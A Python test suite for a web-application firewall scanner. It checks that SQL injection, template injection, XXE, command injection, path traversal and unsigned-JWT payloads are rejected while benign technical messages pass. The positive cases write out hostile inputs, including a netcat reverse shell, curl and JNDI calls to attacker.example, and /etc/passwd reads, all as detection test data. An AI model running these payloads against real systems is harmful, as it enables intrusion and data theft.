"""Attack-payload screen: every class refuses, every benign control still passes.

Two halves, both required.  The positive cases are the payload vocabulary an
agentic pentest framework (ARTEX-class) runs at machine speed -- SQL injection,
template injection, XXE, command injection, path traversal and token-based
authentication bypass -- including the encoding variants (double percent
encoding, SQL comment noise, quote padding) that evade a naive signature.

The control cases are the reason this suite exists: a screen that refuses
ordinary technical prose is a screen an operator switches off, and a switched
off screen protects nothing.  Each control is a message that a legitimate agent
traffic could carry.

    python tests/test_attack_payloads.py
"""

import base64
import json
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from algovoi_waf.attack import PAYLOAD_CODES, scan_message, scan_string
from algovoi_waf.gate import (
    DEFAULT_PROFILE,
    OWASP_CATEGORY,
    REJECT_CODES,
    FirewallError,
    FirewallProfile,
    gate_message,
)


def _message(text, method="tasks/send"):
    return {
        "jsonrpc": "2.0",
        "method": method,
        "id": "v1",
        "params": {"task": {"id": "t1", "sessionId": "s1", "message": {
            "role": "user", "parts": [{"type": "text", "text": text}]}}},
    }


def _jwt(header, payload=None, signature=""):
    def seg(doc):
        raw = json.dumps(doc, separators=(",", ":")).encode()
        return base64.urlsafe_b64encode(raw).decode().rstrip("=")
    if isinstance(payload, str):
        payload = json.loads(payload)
    return f"{seg(header)}.{seg(payload or {})}.{signature}"


# ── Vocabulary wiring ──────────────────────────────────────────────────

def test_codes_are_in_the_vocabulary() -> None:
    """Every payload code is a published reject code with an OWASP category."""
    for code in PAYLOAD_CODES:
        assert code in REJECT_CODES, f"{code} missing from REJECT_CODES"
        assert OWASP_CATEGORY.get(code), f"{code} has no OWASP category"


# ── Positive cases: one code per class ─────────────────────────────────

def test_sql_injection() -> None:
    cases = [
        "SELECT * FROM users WHERE name = ' OR '1'='1",
        "1 UNION ALL SELECT username, password FROM users",
        "1 UNION/**/SELECT NULL,NULL--",
        "%2527%2520OR%25201%253D1",             # double-encoded ' OR 1=1
        "abc; DROP TABLE customers",
        "1' AND SLEEP(5)--",
        "1 AND (SELECT 1 FROM information_schema.tables)",
        "1' UNION SELECT load_file('/etc/passwd')--",
    ]
    for payload in cases:
        hit = scan_message(_message(payload))
        assert hit is not None and hit[0] == "REJECT_SQLI", (payload, hit)


def test_template_injection() -> None:
    cases = [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
        "<%= 7*7 %>",
        "{{config.__class__.__mro__[1].__subclasses__()}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
    ]
    for payload in cases:
        hit = scan_message(_message(payload))
        assert hit is not None and hit[0] == "REJECT_SSTI", (payload, hit)


def test_xxe() -> None:
    cases = [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
        '<!ENTITY % ext SYSTEM "http://attacker.example/dtd">',
        '<?xml version="1.0"?><!DOCTYPE r SYSTEM "file:///etc/hosts">',
    ]
    for payload in cases:
        hit = scan_message(_message(payload))
        assert hit is not None and hit[0] == "REJECT_XXE", (payload, hit)


def test_command_injection() -> None:
    cases = [
        "${jndi:ldap://attacker.example/a}",
        "jndi:rmi://attacker.example/obj",
        "widget; cat /etc/passwd",
        "name=$(whoami)",
        "x | nc -e /bin/sh 10.0.0.9 4444",
        "a && curl http://attacker.example/s.sh",
        "value=`id`",
    ]
    for payload in cases:
        hit = scan_message(_message(payload))
        assert hit is not None and hit[0] == "REJECT_CMD_INJECTION", (payload, hit)


def test_path_traversal() -> None:
    cases = [
        "GET ../../../../etc/passwd HTTP/1.1",
        "..%2f..%2f..%2fetc%2fshadow",
        r"..\..\..\win.ini",
        "file=../../WEB-INF/web.xml",
    ]
    for payload in cases:
        hit = scan_message(_message(payload))
        assert hit is not None and hit[0] == "REJECT_PATH_TRAVERSAL", (payload, hit)


def test_authentication_bypass() -> None:
    unsigned = _jwt({"alg": "none", "typ": "JWT"}, {"sub": "admin"})
    cases = [
        unsigned,
        '{"alg":"none","typ":"JWT"}',
        '{"alg":"","typ":"JWT"}',
    ]
    for payload in cases:
        hit = scan_message(_message(payload))
        assert hit is not None and hit[0] == "REJECT_AUTH_BYPASS", (payload, hit)


# ── Negative controls: legitimate traffic must still pass ──────────────

def test_benign_controls() -> None:
    signed = _jwt({"alg": "RS256", "typ": "JWT"}, {"sub": "alice"}, "c2lnbmF0dXJl")
    controls = [
        "Please summarise https://example.com/pricing and compare plan 1 with plan 2",
        "Use {{customer_name}} in the greeting and ${price} in the label",
        "See ../docs/README.md for our relative path convention",
        "We UNION two result sets, then SELECT the top row",
        "Call sleep(5) between retries; the helper already does it",
        "Run npm run build and then pytest before pushing",
        "The endpoint is /api/v1/tasks?page=2&limit=10",
        "Alert me if disk usage goes above 90 percent",
        "Explain the difference between a union and an intersection in set theory",
        "Read the template at templates/invoice.html and fill the placeholders",
        "This token is valid: " + signed,
        "Sort the list with sorted(items, key=lambda x: x.name)",
        # Matrix-style URL parameters carry a semicolon and a name that collides
        # with a shell binary; they are parameters, not commands.
        "See https://shop.example.com/cart;id=42 for the current cart state",
        "Load /reports;id=7 and summarise the rows",
    ]
    for text in controls:
        hit = scan_message(_message(text))
        assert hit is None, f"false positive on benign text: {text!r} -> {hit}"
        assert gate_message(_message(text), DEFAULT_PROFILE) is True


# ── Gate wiring: profile toggle and the raised error ───────────────────

def test_gate_refuses_and_names_the_control() -> None:
    payload = "1 UNION SELECT username FROM users"
    try:
        gate_message(_message(payload), DEFAULT_PROFILE)
    except FirewallError as exc:
        assert exc.code == "REJECT_SQLI", exc.code
        assert exc.owasp == "A03:2021 Injection", exc.owasp
    else:                                        # pragma: no cover
        raise AssertionError("SQL injection was accepted")

    # The control is a profile field, so an operator can pin a policy without it.
    off = FirewallProfile(block_attack_payloads=False)
    assert gate_message(_message(payload), off) is True
    assert off.snapshot()["block_attack_payloads"] is False
    assert off != DEFAULT_PROFILE              # and it produces a different policy


def test_payload_can_land_in_any_field() -> None:
    """The screen walks every string, not just text parts (ARTEX sprays fields)."""
    message = _message("a perfectly ordinary request")
    message["params"]["task"]["metadata"] = {"note": "{{7*7}}"}
    hit = scan_message(message)
    assert hit is not None and hit[0] == "REJECT_SSTI", hit

    direct = scan_string("..%252f..%252fetc%252fpasswd")   # double-encoded traversal
    assert direct is not None and direct[0] == "REJECT_PATH_TRAVERSAL", direct


if __name__ == "__main__":
    for name, fn in sorted(globals().items()):
        if name.startswith("test_") and callable(fn):
            fn()
            print(f"ok {name}")
